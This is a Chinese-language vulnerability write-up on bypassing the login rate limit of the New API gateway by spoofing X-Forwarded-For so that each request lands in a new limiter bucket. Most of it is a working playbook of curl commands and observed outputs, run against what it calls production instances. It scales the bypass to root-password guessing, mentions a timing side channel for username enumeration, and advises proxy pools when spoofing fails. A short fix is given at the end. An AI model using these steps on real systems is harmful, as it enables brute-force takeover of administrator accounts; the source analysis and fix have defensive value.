# New API 系 /api/user/login 限速绕过：伪造 X-Forwarded-For 自选 CriticalRateLimit 分桶键

## 一句话结论

New API 的登录防爆破限速 `CriticalRateLimit`（默认 20 次 / 1200s）以 `mark + c.ClientIP()` 作分桶键；gin 在未 `SetTrustedProxies` 时直接采信客户端 `X-Forwarded-For` 最左值。攻击者每发请求换一个伪造 XFF，即每发换一个新桶，限速形同虚设 → 对该实例任何账号（含 root/管理员）形成无上限的口令验证通道。

## 已复现实例（两条独立证据链）

| 实例 | 版本/形态 | 实测现象 | 定级 |
|---|---|---|---|
| 生产后端 `:3059` | new-api **0.4.0 官方 tag**；`/api/status` 的 system_name 非默认、server_address 指向自身域名、turnstile_check=false、email_verification=false | 20 发打满（第 19/20 发 429/0B）；同秒加 XFF 立刻 200/78B；去掉 XFF 回 429/0B；125 发带随机 XFF 零 429 | medium |
| 兄弟实例 `:3008` | 某 fork **v5.6.9** | 第 14 发起 429/0B；同秒加 XFF 回 200/96B；`/api/user/reset` 同样被解除；172 发带不同 XFF 零 429 | high（可配 96B/87B 枚举） |

> 两个实例业务体长度不同（0.4.0=78B；fork v5.6.9=96B/87B），**判据看「200 vs 429 的双向分叉」，不要抄死字节数**。

## 原理（源码判据，v0.4.0.0 官方 tag 与 fork 同构）

- `middleware/rate-limit.go`
  - `memoryRateLimiter`: `key := mark + c.ClientIP()`
  - `redisRateLimiter`: `redisIPRateLimitKey(mark, c.ClientIP())`
  - `CriticalRateLimit()` → `rateLimitFactory(CriticalRateLimitNum, CriticalRateLimitDuration, "CT")`
- `common/constants.go`: `CriticalRateLimitNum = 20`、`CriticalRateLimitDuration = 20 * 60`
- `main.go`: `server := gin.New()`；**全树 grep 无 `SetTrustedProxies` / `TrustedPlatform` / `RemoteIPHeaders`**
- `go.mod`: `gin-gonic/gin v1.9.1` → 未收紧可信代理时 `c.ClientIP()` 取 XFF 最左值
- `router/api-router.go`: `/api/user/login`、`/api/user/register`、`/api/user/verification`、`/api/user/reset_password` 共用 `middleware.CriticalRateLimit()` 的 `"CT"` 桶 → 一处绕过，全线解除

## 前置条件

- 目标直连可达；**必须 `curl --noproxy '*'` 直连源站口**（走平台代理会改写源 IP，结论失真）
- 无需任何凭据（认证前缺陷）
- 429 由**应用层**产生：`Content-Length: 0` 空体；若是 nginx/CDN 拦截页则加 XFF 无效
- 部署未收紧可信代理（gin 未 `SetTrustedProxies`）
- 实例 `turnstile_check=false`、`email_verification=false`（`GET /api/status` 可读）→ 无验证码、无账号锁定的第二道闸

## 复现步骤

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=http://<IP>:<PORT>
```

### 0) 指纹（1 发）

```bash
curl -sS -m 12 --noproxy '*' $T/api/status
# 读 version / system_name / server_address / setup / turnstile_check / email_verification
```

### A) 打满应用层桶（得到 429 基线）

```bash
for i in $(seq 1 20); do
  curl -sS -m 12 --noproxy '*' -A "$UA" -o /dev/null -w "%{http_code} %{size_download}\n" \
    -X POST $T/api/user/login -H 'Content-Type: application/json' \
    --data '{"username":"zz_probe_<rand>","password":"Zz!Probe9"}'
  sleep 1
done
# 0.4.0 实测：1-18 次 200/78B；第 19、20 次 429/0B（应用层空体）
# fork v5.6.9 实测：1-13 次 200；14-20 次 429/0B（桶容量会被既有流量提前消耗）
```

### B) 同一秒加伪造 XFF → 换桶铁证

```bash
curl -sS -m 12 --noproxy '*' -A "$UA" -X POST $T/api/user/login \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 203.0.113.234' \
  --data '{"username":"zz_xff_probe","password":"Zz!Probe9"}' \
  -w '\n[%{http_code} %{size_download}]\n'
# 0.4.0 实测：[200 78] {"message":"用户名或密码错误，或用户已被封禁","success":false}
# fork 实测：  [200 96] {"message":"登录失败：用户名或邮箱不存在，请检查输入信息","success":false}
```

### C) 立刻去掉 XFF → 回到 429（证明不是桶自然过期）

```bash
# 与 A 相同的请求，不带 X-Forwarded-For，紧接着发 1 发
# 实测：[429 0]
```

### D) 规模化（每发换一个随机公网 XFF）

```bash
# 以 60 条 root 口令候选为例，逐发换 203.0.113.x / 198.51.100.x / 192.0.2.x
# 实测 60/60 → 200/78B，md5=4e078f9631e9bdbb41db5963248b42dd，零 Set-Cookie，429_count=0
# 累计 125 发带 XFF：429_count=0
```

### E) "CT" 桶共用的旁证（fork v5.6.9 实测；0.4.0 源码同构）

```bash
curl -sS -m 12 --noproxy '*' -A "$UA" -X POST $T/api/user/reset \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 203.0.113.188' \
  --data '{"email":"probe@example.invalid","token":"deadbeef"}' \
  -w '\n[%{http_code} %{size_download}]\n'
# 带 XFF: [200 60] {"message":"重置链接非法或已过期","success":false}
# 同秒不带 XFF: [429 0]
```

## 判据表

| 观察 | 结论 |
|---|---|
| 无 XFF 连发到第 N 发转 `429` 且 `Content-Length: 0` | 应用层 CriticalRateLimit 桶已满 |
| **同一分钟**内：无 XFF=429/0B，加伪造 XFF=200/业务 JSON，去掉再回 429/0B（双向可逆） | 分桶键由客户端头控制，绕过成立（**单向 200 不能证明**，可能只是桶没满） |
| 批量带随机 XFF，`429_count=0`（实测 125 发） | 持续有效，非偶然 |
| reset/login 同秒一 429 一 200 | "CT" 桶共用，一处绕过全线解除 |

## 部署/代际差异（防误判，很重要）

- 同一主机不同端口可能是**独立实例、独立桶**：0.4.0 的 `:3059` 与 `:3039` 均可换桶；同主机 0.6.0-rc.9 的 `:443/:3033` 该路由已回 401（另有鉴权变化）。
- **同族另一站点的主站 :3000 构建实测 4 种转发头（X-Forwarded-For / X-Real-IP / Forwarded / CF-Connecting-IP）均不能换桶** → 该缺陷属「部署是否收紧可信代理」的配置/代际问题，不是全族默认中招。遇到不生效不要判定漏洞不存在，先分清 429 来源（应用层空体 vs nginx/CDN 页面），必要时改用多出口 IP/代理池。
- 结论：**官方 0.4.0 默认部署（无 SetTrustedProxies）即可中**，已验证于生产实例。

## 失败时的常见原因

1. 走了平台代理/mitmproxy → 出口 IP 被改写或请求被缓存，XFF 生效性判断失真。必须 `--noproxy '*'` 直连源站口。
2. 429 其实是 nginx/CDN 层（有 HTML 错误页、Server 头、非空体）→ 加 XFF 当然无效。
3. gin 已 `SetTrustedProxies`/`RemoteIPHeaders` 收紧 → 改试其它转发头或多出口 IP。
4. 桶没满就测 → 必须构造「满 → 加 XFF 200 → 去掉 429」双向可逆。
5. 目标有验证码（turnstile_check=true）→ 限速绕过不等于可爆破，先读 `/api/status`。

## 影响与定级

- 把「20 次/1200s」变成「无上限」，等价于给该实例任何账号（含 root/管理员）开无限速口令验证通道。
- 单独定 **medium**（绕过不等于账号接管，需口令命中）；若叠加用户名存在性 oracle（如某实例 root 响应慢约 42ms 的时延侧信道）可升 **high**。
- **不涉及业务鉴权**：AdminAuth/RootAuth 仍有效，不要误报成访问控制绕过。

## 修复

```go
router.SetTrustedProxies([]string{"真实反代网段"})   // 只信任真实代理
// 或限速键改用「账号名 + 真实网段」
// 或在入口删除客户端传入的 X-Forwarded-For
```